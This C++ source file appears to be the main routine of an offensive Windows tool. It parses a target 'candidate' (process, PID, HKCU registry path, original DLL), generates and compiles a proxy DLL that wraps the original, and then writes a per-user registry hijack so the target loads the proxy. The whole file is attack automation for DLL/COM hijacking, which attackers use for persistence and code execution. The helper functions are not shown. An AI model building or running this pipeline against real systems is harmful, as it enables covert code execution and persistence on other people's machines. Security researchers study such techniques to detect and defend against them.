#include "orchestrator.h"

#include "candidate.h"
#include "proxy_builder.h"
#include "registry.h"
#include "text_utils.h"

#include <filesystem>
#include <iostream>

namespace fs = std::filesystem;

namespace pipeline {

int runPipeline(const PipelineOptions& options) {
    const fs::path projectRoot = fs::current_path();
    const fs::path inputPath = fs::absolute(options.inputPath);
    const fs::path buildDir = fs::absolute(options.outputDir);

    std::cout << "[*] Reading candidate row from: " << inputPath.string() << '\n';
    const CandidateInput candidate = parseCandidateInput(inputPath);

    const std::wstring originalDllPath = resolveDllPath(candidate.dllPath);
    const std::string dllBaseName = getDllBaseName(candidate.dllPath);

    std::wcout << L"[+] Process          : " << utf8ToWide(candidate.process) << L'\n';
    std::wcout << L"[+] PID              : " << utf8ToWide(candidate.pid) << L'\n';
    std::wcout << L"[+] HKCU path        : " << utf8ToWide(candidate.hkcuPath) << L'\n';
    std::wcout << L"[+] Original DLL     : " << originalDllPath << L'\n';
    std::wcout << L"[+] Proxy base name  : " << utf8ToWide(dllBaseName) << L'\n';

    std::cout << "[*] Generating proxy sources in: " << buildDir.string() << '\n';
    generateProxySources(projectRoot, buildDir, originalDllPath, dllBaseName, options.pythonExe);

    fs::path proxyDllPath;
    if (!options.skipBuild) {
        std::cout << "[*] Building proxy DLL...\n";
        proxyDllPath = buildProxyDll(buildDir, dllBaseName);
        std::wcout << L"[+] Proxy DLL built  : " << proxyDllPath.wstring() << L'\n';
    } else {
        proxyDllPath = fs::weakly_canonical(buildDir / (dllBaseName + ".dll"));
        std::cout << "[*] Skipping build step.\n";
    }

    if (!options.skipRegistry) {
        std::cout << "[*] Writing HKCU registry hijack...\n";
        createHijackRegistry(utf8ToWide(candidate.hkcuPath), proxyDllPath.wstring());
    } else {
        std::cout << "[*] Skipping registry step.\n";
    }

    std::cout << "[+] Pipeline completed successfully.\n";
    return 0;
}

} // namespace pipeline
